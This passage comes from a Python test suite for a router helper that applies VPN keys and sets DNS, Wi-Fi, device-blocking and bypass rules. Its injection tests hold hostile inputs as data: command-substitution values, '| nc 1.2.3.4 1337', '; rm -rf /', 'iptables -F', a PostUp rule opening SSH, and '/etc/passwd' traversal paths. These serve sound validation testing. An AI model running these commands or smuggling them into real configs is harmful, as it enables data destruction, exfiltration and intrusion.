        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        (self.router / 'dns.conf').unlink(missing_ok=True)
        res = self.run_helper('set-mode', 'full')
        self.assertIn('mode=full', res.stdout)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('dhcp.@dnsmasq[0].server'), ['195.208.4.1'])
        self.assertEqual(db.get('dhcp.@dnsmasq[0].noresolv'), '1')

        # 2. When no DNS anywhere but existing dhcp.@dnsmasq[0].server exists, verify it is NOT deleted.
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=[])
        db = json.loads((self.root / 'uci.json').read_text())
        db['dhcp.@dnsmasq[0].server'] = ['1.1.1.1']
        db['dhcp.@dnsmasq[0].noresolv'] = '1'
        db.pop('network.wan.dns', None)
        (self.root / 'uci.json').write_text(json.dumps(db))
        res = self.run_helper('set-mode', 'full')
        self.assertIn('mode=full', res.stdout)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('dhcp.@dnsmasq[0].server'), ['1.1.1.1'])

        # 3. When no DNS anywhere and server is empty, verify noresolv is not '1'.
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=[])
        db = json.loads((self.root / 'uci.json').read_text())
        db.pop('dhcp.@dnsmasq[0].server', None)
        db['dhcp.@dnsmasq[0].noresolv'] = '1'
        db.pop('network.wan.dns', None)
        (self.root / 'uci.json').write_text(json.dumps(db))
        res = self.run_helper('set-mode', 'full')
        self.assertIn('mode=full', res.stdout)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertNotEqual(db.get('dhcp.@dnsmasq[0].noresolv'), '1')
        self.assertEqual(db.get('dhcp.@dnsmasq[0].noresolv'), '0')
        self.assertNotIn('dhcp.@dnsmasq[0].server', db)

    def config(self,endpoint='vpn.example:443',extra=''):
        path=self.router/'secrets'/'test.conf'
        path.write_text('PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\nPublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\nAddress = 10.0.0.2/32\nJc = 4\nEndpoint = '+endpoint+'\n'+extra)
        return path

    def test_malicious_endpoints_rejected_before_mutation(self):
        for endpoint in ('192.0.2.1;echo PWN:443','$(id):443','host&value:443','a/b:443','-host:443','a..b:443','999.1.1.1:443','host:0','host:65536','[::1]:443','host:443\u2028Endpoint=x:1',r'\166pn.example:443'):
            with self.subTest(endpoint=endpoint):
                before=self.routes.read_bytes()
                self.run_helper('apply-key','awg0',str(self.config(endpoint)),ok=False)
                self.assertEqual(self.routes.read_bytes(),before)
                self.assertEqual(json.loads((self.root/'uci.json').read_text()),{})
                self.assertFalse((self.root/'commands.jsonl').exists())

    def test_command_separator_rejected_before_any_write(self):
        self.run_helper('apply-key','awg0',str(self.config('192.0.2.1;printf PROBE:443')),ok=False)
        self.assertEqual(json.loads((self.root/'uci.json').read_text()),{})
        self.assertFalse((self.root/'commands.jsonl').exists())

    def test_apply_key_path_traversal_rejected(self):
        evil_paths = [
            str(self.root / 'other.conf'),
            str(self.router / 'secrets' / '..' / 'secrets' / 'test.conf'),
            '/etc/passwd',
            '/tmp/test.conf',
        ]
        for path in evil_paths:
            with self.subTest(path=path):
                res = self.run_helper('apply-key', 'awg0', path, ok=False)
                self.assertTrue('config must be in' in res.stderr or 'path traversal detected' in res.stderr)

    def test_duplicates_rejected_and_prefix_cannot_mask_endpoint(self):
        self.run_helper('apply-key','awg0',str(self.config(extra=' Endpoint = evil.example:1\n')),ok=False)
        path=self.config(extra='EndpointExtra = fake.example:1\n')
        result=self.run_helper('keys')
        self.assertIn('|vpn.example:443|',result.stdout)
        self.assertNotIn('fake.example',result.stdout)
        self.run_helper('apply-key','awg0',str(path))
        self.assertIn("PRIMARY_EP='vpn.example'",self.routes.read_text())

    def test_optional_fields_export_and_reapply(self):
        fields={'ContentPaddingAddition':'11','RekeyAfterTime':'120','RekeyTimeout':'7','RejectAfterTime':'240','KeepaliveTimeout':'30','MaxHandshakeAttempts':'12','I1':'<b 0x1234> <rd 4>'}
        self.run_helper('apply-key','awg0',str(self.config(extra=''.join(k+' = '+v+'\n' for k,v in fields.items()))))
        before=json.loads((self.root/'uci.json').read_text())
        self.run_helper('export-key','awg0','recovery')
        exported=self.router/'secrets'/'recovery.conf'
        for k,v in fields.items(): self.assertIn(k+' = '+v,exported.read_text())
        self.run_helper('apply-key','awg0',str(exported))
        self.assertEqual(json.loads((self.root/'uci.json').read_text()),before)

    def test_crlf_spacing_and_literal_generated_assignment(self):
        path=self.config('192.0.2.1:51820')
        path.write_bytes(path.read_text().replace('Endpoint = ',' \tEndpoint \t=\t').replace('\n','\r\n').encode())
        self.run_helper('apply-key','awg0',str(path))
        result=subprocess.run(['/bin/sh','-c','. "$1"; printf "%s" "$PRIMARY_EP"','sh',str(self.routes)],capture_output=True,text=True)
        self.assertEqual(result.stdout,'192.0.2.1')

    def tzdata(self,name):
        for base in zoneinfo.TZPATH:
            p=Path(base)/name
            if p.is_file(): return base64.b64encode(p.read_bytes()).decode()
        self.fail('System TZif not available: '+name)

    def set_rule(self,zone='Europe/Moscow',cutoff='22:00',schedule='-',daily=0):
        self.run_helper('ctl-set',MAC,stdin=f'down=0\nup=0\ndaily={daily}\ncutoff={cutoff}\nschedule={schedule}\ntimezone={zone}\ntzdata={self.tzdata(zone)}\n')

    def test_timezone_independent_of_router_and_phone_midnight_resets(self):
        self.set_rule(daily=30)
        state=self.root/'pilot-ctl'; state.write_text(MAC+' 20261023 30 0\n')
        self.env['TEST_NOW']='2026-10-23T21:30:00+00:00'
        out=self.run_helper('ctl-list').stdout
        self.assertIn('|0||Europe/Moscow|',out)
        (self.root/'TZ').write_text('America/New_York\n')
        self.assertEqual(self.run_helper('ctl-list').stdout.split('rule=')[1],out.split('rule=')[1])
        self.env['TEST_NOW']='2026-10-23T19:30:00+00:00'
        self.assertIn('|cutoff|Europe/Moscow|',self.run_helper('ctl-list').stdout)

    def test_dst_and_midnight_window_without_app(self):
        self.set_rule(zone='Europe/Berlin',cutoff='-',schedule='1234567@08:00-09:00')
        for now in ('2026-01-15T07:30:00+00:00','2026-07-15T06:30:00+00:00',
                    '2026-03-29T06:30:00+00:00','2026-10-25T07:30:00+00:00'):
            self.env['TEST_NOW']=now
            self.assertIn('|0||Europe/Berlin|',self.run_helper('ctl-list').stdout)
        self.env['TEST_NOW']='2026-07-15T07:30:00+00:00'
        self.assertIn('|schedule|Europe/Berlin|',self.run_helper('ctl-list').stdout)
        self.set_rule(zone='Europe/Moscow',cutoff='-',schedule='1@00:00-02:00;7@23:00-24:00')
        for now in ('2026-10-25T20:30:00+00:00','2026-10-25T21:30:00+00:00'):
            self.env['TEST_NOW']=now
            self.assertIn('|0||Europe/Moscow|',self.run_helper('ctl-list').stdout)
        self.assertEqual(len((self.router/'device-rules').read_text().splitlines()),1)

    def test_legacy_rule_freezes_zone_before_router_change(self):
        (self.root/'TZ').write_text('MSK-3\n')
        (self.router/'device-rules').write_text(MAC+'\t0\t0\t0\t22:00\t-\n')
        self.run_helper('set-timezone','UTC','UTC0')
        self.assertIn('\tMSK-3\t-',(self.router/'device-rules').read_text())
        self.env['TEST_NOW']='2026-10-23T19:30:00+00:00'
        self.assertIn('|cutoff|-|MSK-3',self.run_helper('ctl-list').stdout)

    def assert_no_success(self, result):
        self.assertNotEqual(result.returncode, 0)
        text=result.stdout
        self.assertNotIn('ok', text)
        self.assertNotIn('bypass=', text)
        self.assertNotIn('watchdog=1', text)
        self.assertNotIn('handshake=1', text)

    def test_missing_bypass_file_is_not_success(self):
        off_res=self.run_helper('set-bypass','192.0.2.50','off',ok=False)
        self.assert_no_success(off_res)
        self.assertIn('bypass file missing', off_res.stderr)

        on_res=self.run_helper('set-bypass','192.0.2.50','on')
        self.assertIn('bypass=on', on_res.stdout)
        hook = self.root/'hotplug'/'iface'/'30-pc-bypass'
        self.assertTrue(hook.exists())
        self.assertIn('BYPASS_IPS="192.0.2.50', hook.read_text())

        hook.write_text('# broken without BYPASS_IPS\n')
        bad_res=self.run_helper('set-bypass','192.0.2.51','on',ok=False)
        self.assert_no_success(bad_res)
        self.assertIn('BYPASS_IPS', bad_res.stderr)

    def bypass_file(self):
        path=self.root/'hotplug'/'iface'
        path.mkdir(parents=True, exist_ok=True)
        f=path/'30-pc-bypass'
        if not f.exists(): f.write_text('BYPASS_IPS=""\n')
        return f

    def test_ip_rule_refusal_is_not_success(self):
        f = self.bypass_file()
        before = f.read_text()
        self.env['IP_RULE_FAIL']='1'
        result=self.run_helper('set-bypass','192.0.2.50','on',ok=False)
        self.assert_no_success(result)
        self.assertEqual(f.read_text(), before)
        self.assertNotIn('192.0.2.50', f.read_text())

    def test_host_route_without_prefix_counts_as_the_rule(self):
        f = self.bypass_file()
        self.env['RULE_BARE']='1'
        result=self.run_helper('set-bypass','192.0.2.50','on')
        self.assertIn('bypass=on', result.stdout)
        self.assertIn('192.0.2.50', f.read_text())
        self.env['IP_RULE_EXISTS']='1'
        again=self.run_helper('set-bypass','192.0.2.50','on')
        self.assertIn('bypass=on', again.stdout)
        kept=self.run_helper('set-bypass','192.0.2.50','off', ok=False)
        self.assert_no_success(kept)
        self.assertIn('ip rule still present', kept.stderr)
        self.assertIn('192.0.2.50', f.read_text())

    def test_watchdog_commands_removed(self):
        for cmd in ('set-watchdog', 'restart-watchdog', 'set-watchdog-params'):
            result = self.run_helper(cmd, 'on', ok=False)
            self.assertNotIn('watchdog=', result.stdout)

    def test_probe_failover_to_provider_when_all_vpns_stop(self):
        # Issue #15: In auto mode, when all vpns are inactive or fail probe,
        # probe automatically fails over to provider (direct).
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True, exist_ok=True)
        db = json.loads((self.root / 'uci.json').read_text())
        db['network.awg0.proto'] = 'amneziawg'
        db['network.awg0.dns'] = '198.51.100.10'
        (self.root / 'uci.json').write_text(json.dumps(db))
        (self.bin / 'awg').write_text('#!/bin/sh\necho "peer 0"\n')
        (self.bin / 'awg').chmod(0o755)
        (self.root / 'active').write_text('awg0\n')
        (self.router / 'force').unlink(missing_ok=True)
        # VPNs do not answer (only WAN answers)
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1'
        self.run_helper('probe')
        self.assertEqual((self.root / 'active').read_text().strip(), 'direct')

    def test_ifup_nonzero_is_not_success(self):
        self.env['IFUP_FAIL']='1'
        result=self.run_helper('restart-vpn','awg0',ok=False)
        self.assert_no_success(result)
        self.assertIn('ifup', result.stderr)

    def test_device_list_lan_prefix_wider_than_24(self):
        (self.root/'uci.json').write_text(json.dumps({'network.lan.ipaddr': '10.10.0.1/16'}))
        (self.router/'blocked-ips').write_text('10.10.1.20\n10.8.0.2\n')
        (self.root/'ip-neigh').write_text(
            '10.10.1.20 lladdr aa:bb:cc:dd:ee:01 REACHABLE\n'
            '10.10.0.1 lladdr aa:bb:cc:dd:ee:00 REACHABLE\n'
            '10.10.255.255 lladdr aa:bb:cc:dd:ee:fe REACHABLE\n'
            '10.8.0.2 lladdr aa:bb:cc:dd:ee:02 REACHABLE\n'
            '8.8.8.8 lladdr aa:bb:cc:dd:ee:03 REACHABLE\n'
        )
        result = self.run_helper('devices')
        self.assertIn('10.10.1.20|aa:bb:cc:dd:ee:01||0|1|1|||||||ip||', result.stdout)
        self.assertNotIn('10.10.0.1|', result.stdout)
        self.assertNotIn('10.10.255.255', result.stdout)
        self.assertNotIn('10.8.0.2', result.stdout)
        self.assertNotIn('8.8.8.8', result.stdout)

        # Netmask defined separately from ipaddr
        (self.root/'uci.json').write_text(json.dumps({
            'network.lan.ipaddr': '10.10.0.1',
            'network.lan.netmask': '255.255.0.0',
        }))
        result2 = self.run_helper('devices')
        self.assertIn('10.10.1.20|aa:bb:cc:dd:ee:01||0|1|1|||||||ip||', result2.stdout)
        self.assertNotIn('10.10.0.1|', result2.stdout)
        self.assertNotIn('10.10.255.255', result2.stdout)
        self.assertNotIn('10.8.0.2', result2.stdout)
        self.assertNotIn('8.8.8.8', result2.stdout)

    def test_set_wifi_accepts_64_hex_psk_and_rejects_invalid(self):
        (self.root / 'uci.json').write_text(json.dumps({'wireless.radio0': 'wifi-device'}))

        # 64-hex string accepted
        hex_64 = "0123456789abcdef" * 4
        res = self.run_helper('set-wifi', '0', stdin=f"key={hex_64}\n")
        self.assertIn('ok', res.stdout)

        # Standard 8-63 passphrase accepted
        res = self.run_helper('set-wifi', '0', stdin="key=ValidPassphrase123\n")
        self.assertIn('ok', res.stdout)

        # 64-char non-hex string rejected
        res = self.run_helper('set-wifi', '0', stdin=f"key={'g' * 64}\n", ok=False)
        self.assertIn("64-character key must be hexadecimal", res.stderr)

        # < 8 char string rejected
        res = self.run_helper('set-wifi', '0', stdin="key=short\n", ok=False)
        self.assertIn("password shorter than 8 characters", res.stderr)

        # > 64 char string rejected
        res = self.run_helper('set-wifi', '0', stdin=f"key={'a' * 65}\n", ok=False)
        self.assertIn("password longer than 63 characters", res.stderr)

    def test_apply_key_rejects_command_substitution_and_invalid_formats(self):
        p1 = self.router / 'secrets' / 'evil_pk.conf'
        p1.write_text('PrivateKey = $(reboot)\nPublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\nAddress = 10.0.0.2/32\nJc = 4\nEndpoint = vpn.example:443\n')
        self.run_helper('apply-key', 'awg0', str(p1), ok=False)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p2 = self.config(extra='I1 = $(reboot)\n')
        self.run_helper('apply-key', 'awg0', str(p2), ok=False)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p3 = self.config(extra='HeaderProtectionKey = $(reboot)\n')
        self.run_helper('apply-key', 'awg0', str(p3), ok=False)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p4 = self.router / 'secrets' / 'evil_jc.conf'
        p4.write_text('PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\nPublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\nAddress = 10.0.0.2/32\nJc = $(reboot)\nEndpoint = vpn.example:443\n')
        self.run_helper('apply-key', 'awg0', str(p4), ok=False)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p5 = self.config(extra='PostUp = iptables -I INPUT -p tcp --dport 22 -j ACCEPT\n')
        res5 = self.run_helper('apply-key', 'awg0', str(p5), ok=False)
        self.assertIn("forbidden command directive: PostUp", res5.stderr)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p6 = self.config(extra='pre_down = /bin/sh -c reboot\n')
        res6 = self.run_helper('apply-key', 'awg0', str(p6), ok=False)
        self.assertIn("forbidden command directive: pre_down", res6.stderr)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p7 = self.config(extra='# $(reboot)\n')
        self.run_helper('apply-key', 'awg0', str(p7), ok=False)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        # Single I1 test verifying rejection is strictly from ';' / invalid format
        p_i1 = self.router / 'secrets' / 'single_i1_cmd.conf'
        p_i1.write_text(
            "PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n"
            "PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n"
            "Address = 10.0.0.2/32\n"
            "Jc = 4\n"
            "Endpoint = vpn.example:443\n"
            "I1 = <r 2>; iptables -F\n"
        )
        res_i1 = self.run_helper('apply-key', 'awg0', str(p_i1), ok=False)
        self.assertIn("invalid format for I1", res_i1.stderr)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        # Single I2–I5 tests verifying each init packet format is validated and commands are rejected
        for idx, evil_val in enumerate([
            "<rd 4> && reboot",
            "<rc 8> | nc 1.2.3.4 1337",
            "<t>; rm -rf /",
            "<b 0x1234> ; uci set firewall.test=1",
        ], start=2):
            p_i = self.router / 'secrets' / f'single_i{idx}_cmd.conf'
            p_i.write_text(
                "PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n"
                "PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n"
                "Address = 10.0.0.2/32\n"
                "Jc = 4\n"
                "Endpoint = vpn.example:443\n"
                f"I{idx} = {evil_val}\n"
            )
            res_i = self.run_helper('apply-key', 'awg0', str(p_i), ok=False)
            self.assertIn(f"invalid format for I{idx}", res_i.stderr)
            self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        p9 = self.config(extra='I1 = <r 2>$(reboot)\n')
        self.run_helper('apply-key', 'awg0', str(p9), ok=False)
        self.assertEqual(json.loads((self.root / 'uci.json').read_text()), {})

        # Keys with benign prefixes (e.g. ScriptTimeout, CommandOption, PostUpdate) must NOT be rejected
        p_benign = self.router / 'secrets' / 'benign_directive_prefixes.conf'
        p_benign.write_text(
            "PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n"
            "PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n"
            "Address = 10.0.0.2/32\n"
            "Jc = 4\n"
            "Endpoint = vpn.example:443\n"
            "ScriptTimeout = 30\n"
            "CommandOption = fast\n"
            "PostUpdate = off\n"
        )
        res_benign = self.run_helper('apply-key', 'awg0', str(p_benign))
        self.assertIn('address=10.0.0.2/32', res_benign.stdout)

    def test_amnezia_wg_2_random_bytes_init_packet_accepted(self):
        awg2_conf = (
            "[Interface]\n"
            "PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n"
            "Address = 100.101.219.172/32\n"
            "Jc = 5\n"
            "Jmin = 10\n"
            "Jmax = 80\n"
            "S1 = 1131\n"
            "S2 = 1018\n"
            "S3 = 943\n"
            "S4 = 12\n"
            "H1 = 1\n"
            "H2 = 2\n"
            "H3 = 3\n"
            "H4 = 4\n"
            "HeaderProtectionKey = aGVsbG9oZWFkZXJwcm90ZWN0aW9ua2V5MTIzNDU2Nzg=\n"
            "RekeyAfterTime = 100-120\n"
            "RekeyTimeout = 3-8\n"
            "RejectAfterTime = 150-180\n"
            "KeepaliveTimeout = 7-13\n"
            "MaxHandshakeAttempts = 15-20\n"
            "ContentPaddingAddition = 10-100\n"
            "I1 = <r 2><b 0x818000010001000000000354526b044d61696c0272550000010001c00c000100010000001e00045fa32938>\n"
            "I2 = <rd 4>\n"
            "I3 = <rc 8>\n"
            "I4 = <t>\n"
            "I5 = <b 0xabcd>\n"
            "\n"
            "[Peer]\n"
            "PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n"
            "PresharedKey = aGVsbG9wcmVzaGFyZWRrZXkxMjM0NTY3ODkwMTIzNDU2Nzg=\n"
            "Endpoint = 153.76.213.249:1961\n"
            "AllowedIPs = 0.0.0.0/0, ::/0\n"
            "PersistentKeepalive = 25-35\n"
        )
        p = self.router / 'secrets' / 'awg2.conf'
        p.write_text(awg2_conf)
        res = self.run_helper('apply-key', 'awg0', str(p))
        self.assertIn('address=100.101.219.172/32', res.stdout)
        data = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(data.get('network.awg0.awg_jc'), '5')
        self.assertEqual(data.get('network.awg0.awg_s3'), '943')
        self.assertEqual(data.get('network.awg0.awg_s4'), '12')
        self.assertEqual(data.get('network.awg0.awg_i1'), '<r 2><b 0x818000010001000000000354526b044d61696c0272550000010001c00c000100010000001e00045fa32938>')
        self.assertEqual(data.get('network.awg0.awg_i2'), '<rd 4>')
        self.assertEqual(data.get('network.awg0.awg_i3'), '<rc 8>')
        self.assertEqual(data.get('network.awg0.awg_i4'), '<t>')
        self.assertEqual(data.get('network.awg0.awg_i5'), '<b 0xabcd>')
        self.assertEqual(data.get('network.awg0.awg_rekey_after_time'), '100-120')
        self.assertEqual(data.get('network.awg0_peer.persistent_keepalive'), '25-35')

    def test_real_amnezia_wg_config_accepted(self):
        real_conf = (
            "[Interface]\n"
            "PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n"
            "Address = 10.0.0.2/32\n"
            "Jc = 4\n"
            "Jmin = 40-50\n"
            "Jmax = 70-100\n"
            "S1 = 15-30\n"
            "S2 = 20-40\n"
            "H1 = 1-10\n"
            "HeaderProtectionKey = aGVsbG9oZWFkZXJwcm90ZWN0aW9ua2V5MTIzNDU2Nzg=\n"
            "I1 = <b 0x1234><rd 4><b 0xabcd>\n"
            "\n"
            "[Peer]\n"
            "PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n"
            "Endpoint = 192.0.2.1:51820\n"
            "AllowedIPs = 0.0.0.0/0\n"
            "PersistentKeepalive = 25\n"
        )
        p = self.router / 'secrets' / 'real.conf'
        p.write_text(real_conf)
        res = self.run_helper('apply-key', 'awg0', str(p))
        self.assertIn('address=10.0.0.2/32', res.stdout)
        data = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(data.get('network.awg0.awg_jmin'), '40-50')
        self.assertEqual(data.get('network.awg0.awg_s1'), '15-30')
        self.assertEqual(data.get('network.awg0.awg_header_protection_key'), 'aGVsbG9oZWFkZXJwcm90ZWN0aW9ua2V5MTIzNDU2Nzg=')
        self.assertEqual(data.get('network.awg0.awg_i1'), '<b 0x1234><rd 4><b 0xabcd>')

    def test_wifi_special_characters_stored_safely(self):
        (self.root / 'uci.json').write_text(json.dumps({'wireless.radio0': 'wifi-device'}))
        special_ssid = "My$Net'\"Work"
        special_key = "P@$$w0rd'\"123"
        res = self.run_helper('set-wifi', '0', stdin=f"ssid={special_ssid}\nkey={special_key}\n")
        self.assertIn('ok', res.stdout)
        data = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(data.get('wireless.default_radio0.ssid'), special_ssid)
        self.assertEqual(data.get('wireless.default_radio0.key'), special_key)

    def test_wifi_settings_caps_and_set_wifi_advanced_options(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'wireless.radio0': 'wifi-device',
            'wireless.radio0.band': '5g',
            'wireless.radio0.channel': '36',
            'wireless.radio0.htmode': 'HE80',
            'wireless.radio0.country': 'DE',
            'wireless.radio0.txpower': '20',
            'wireless.default_radio0': 'wifi-iface',
            'wireless.default_radio0.ssid': 'Home',
            'wireless.default_radio0.encryption': 'sae-mixed',
            'wireless.default_radio0.wmm': '1',
            'wireless.default_radio0.isolate': '1',
            'wireless.default_radio0.macfilter': 'allow',
            'wireless.default_radio0.maclist': ['00:11:22:33:44:55'],
            'wireless.default_radio0.ieee80211r': '1',
            'wireless.default_radio0.ieee80211k': '1',
            'wireless.default_radio0.bss_transition': '1',
            'wireless.default_radio0.mobility_domain': '4f57',
            'wireless.default_radio0.ieee80211w': '1',
            'wireless.default_radio0.disassoc_low_ack': '0',
        }))
        settings = self.run_helper('settings').stdout
        self.assertIn('wifi0_country=DE\n', settings)
        self.assertIn('wifi0_wmm=1\n', settings)
        self.assertIn('wifi0_isolate=1\n', settings)
        self.assertIn('wifi0_macfilter=allow\n', settings)
        self.assertIn('wifi0_maclist=00:11:22:33:44:55\n', settings)
        self.assertIn('wifi0_ieee80211r=1\n', settings)
        self.assertIn('wifi0_ieee80211w=1\n', settings)
        self.assertIn('wifi0_disassoc_low_ack=0\n', settings)
        self.assertIn('wifi0_live_txpower=20\n', settings)
        self.assertIn('wifi0_live_mode=AX\n', settings)
        self.assertIn('wifi0_live_freq=5180\n', settings)
        self.assertIn('wifi0_live_noise=-95\n', settings)

        caps = self.run_helper('caps').stdout
        self.assertIn('wifi0_channels=', caps)
        self.assertRegex(caps, r'wifi0_channels=.*\b36\b')
        self.assertNotRegex(caps.split('wifi0_channels=', 1)[1].split('\n', 1)[0], r'\b52\b')
        self.assertRegex(caps, r'wifi0_dfs_channels=.*\b52\b')

        res = self.run_helper(
            'set-wifi', '0',
            stdin=(
                'country=us\n'
                'wmm=0\n'
                'isolate=0\n'
                'macfilter=deny\n'
                'maclist=00:11:22:33:44:55 00:11:22:33:44:66\n'
                'ieee80211r=1\n'
                'ieee80211k=0\n'
                'bss_transition=1\n'
                'mobility_domain=a1b2\n'
                'ieee80211w=2\n'
                'disassoc_low_ack=1\n'
                'multicast_to_unicast=1\n'
                'noscan=1\n'
                'channel=36\n'
                'htmode=HE80\n'
            ),
        )
        self.assertIn('ok', res.stdout)
        data = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(data.get('wireless.radio0.country'), 'US')
        self.assertEqual(data.get('wireless.default_radio0.wmm'), '0')
        self.assertEqual(data.get('wireless.default_radio0.isolate'), '0')
        self.assertEqual(data.get('wireless.default_radio0.macfilter'), 'deny')
        self.assertEqual(data.get('wireless.default_radio0.maclist'), ['00:11:22:33:44:55', '00:11:22:33:44:66'])
        self.assertEqual(data.get('wireless.default_radio0.ieee80211k'), '0')
        self.assertEqual(data.get('wireless.default_radio0.mobility_domain'), 'a1b2')
        self.assertEqual(data.get('wireless.default_radio0.ieee80211w'), '2')
        self.assertEqual(data.get('wireless.default_radio0.multicast_to_unicast'), '1')
        self.assertEqual(data.get('wireless.radio0.noscan'), '1')

        bad_country = self.run_helper('set-wifi', '0', stdin='country=USA\n', ok=False)
        self.assertIn('bad country', bad_country.stderr)
        bad_mac = self.run_helper('set-wifi', '0', stdin='maclist=not-a-mac\n', ok=False)
        self.assertIn('bad mac', bad_mac.stderr)
        bad_md = self.run_helper('set-wifi', '0', stdin='mobility_domain=xyz\n', ok=False)
        self.assertIn('bad mobility domain', bad_md.stderr)
        bad_width = self.run_helper('set-wifi', '0', stdin='channel=149\nhtmode=HE160\n', ok=False)
        self.assertIn('channel and width do not match', bad_width.stderr)
        injected = self.run_helper('set-wifi', '0', stdin='maclist=00:11:22:33:44:55;reboot\n', ok=False)
        self.assertIn('bad mac', injected.stderr)

    def test_set_wifi_allows_6g_160mhz_and_rejects_5g_160_on_channel_149(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'wireless.radio0': 'wifi-device',
            'wireless.radio0.band': '6g',
            'wireless.radio0.channel': '5',
            'wireless.radio0.htmode': 'HE80',
            'wireless.default_radio0': 'wifi-iface',
            'wireless.default_radio0.ssid': 'Home',
        }))
        ok_6g = self.run_helper('set-wifi', '0', stdin='channel=1\nhtmode=HE160\n')
        self.assertIn('ok', ok_6g.stdout)
        data = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(data.get('wireless.radio0.channel'), '1')
        self.assertEqual(data.get('wireless.radio0.htmode'), 'HE160')

        (self.root / 'uci.json').write_text(json.dumps({
            'wireless.radio0': 'wifi-device',
            'wireless.radio0.band': '5g',
            'wireless.radio0.channel': '36',
            'wireless.radio0.htmode': 'HE80',
            'wireless.default_radio0': 'wifi-iface',
            'wireless.default_radio0.ssid': 'Home',
        }))
        bad_5g = self.run_helper('set-wifi', '0', stdin='channel=149\nhtmode=HE160\n', ok=False)
        self.assertIn('channel and width do not match', bad_5g.stderr)

    def test_set_block_rejects_invalid_ipv4(self):
        touch_target = self.root / 'pwned_id'
        cmd_injection = f'1.2.3.$(touch {touch_target})'
        res = self.run_helper('set-block', cmd_injection, '-', 'on', ok=False)
        self.assertIn('bad ip', res.stderr)
        self.assertFalse(touch_target.exists())

        for bad_ip in ('999.999.999.999', '....', '1.2.3.4.5', '1.2.3', '1.2..3', '.1.2.3', '1.2.3.', ''):
            with self.subTest(bad_ip=bad_ip):
                res = self.run_helper('set-block', bad_ip, '-', 'on', ok=False)
                self.assertIn('bad ip', res.stderr)

    def test_backup_creates_archive_with_0600_permissions(self):
        res = self.run_helper('backup')
        self.assertTrue((self.root / 'backup_mode.txt').exists())
        mode_str = (self.root / 'backup_mode.txt').read_text().strip()
        self.assertEqual(mode_str, '0o600')
        content = base64.b64decode(res.stdout.strip())
        self.assertEqual(content, b'dummy-backup-archive-content')

    def write_wan_ifstatus(self, up=True, l3_device='pppoe-wan', address='100.64.0.10', nexthop='100.64.0.1', dns=None):
        payload = {
            'up': up,
            'l3_device': l3_device,
            'device': 'eth1',
            'ipv4-address': [{'address': address, 'mask': 24}] if address else [],
            'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': nexthop}] if nexthop else [],
            'dns-server': dns if dns is not None else ['195.208.4.1', '195.208.5.1'],
            'inactive': {
                'ipv4-address': [{'address': '192.0.2.99', 'mask': 24}],
                'dns-server': ['192.0.2.53']
            }
        }
        (self.root / 'ifstatus.json').write_text(json.dumps(payload, indent=2))
        db_path = self.root / 'uci.json'
        db = json.loads(db_path.read_text()) if db_path.exists() else {}
        db.setdefault('firewall.@zone[0].name', 'wan')
        db.setdefault('firewall.@zone[0].network', 'wan')
        db.setdefault('network.wan.proto', 'dhcp')
        db_path.write_text(json.dumps(db))

    def logged_commands(self, cmd_name=None):
        f = self.root / 'commands.jsonl'
        if not f.exists():
            return []
        items = [json.loads(line) for line in f.read_text().splitlines() if line.strip()]
        if cmd_name:
            return [args for name, args in items if name == cmd_name]
        return items

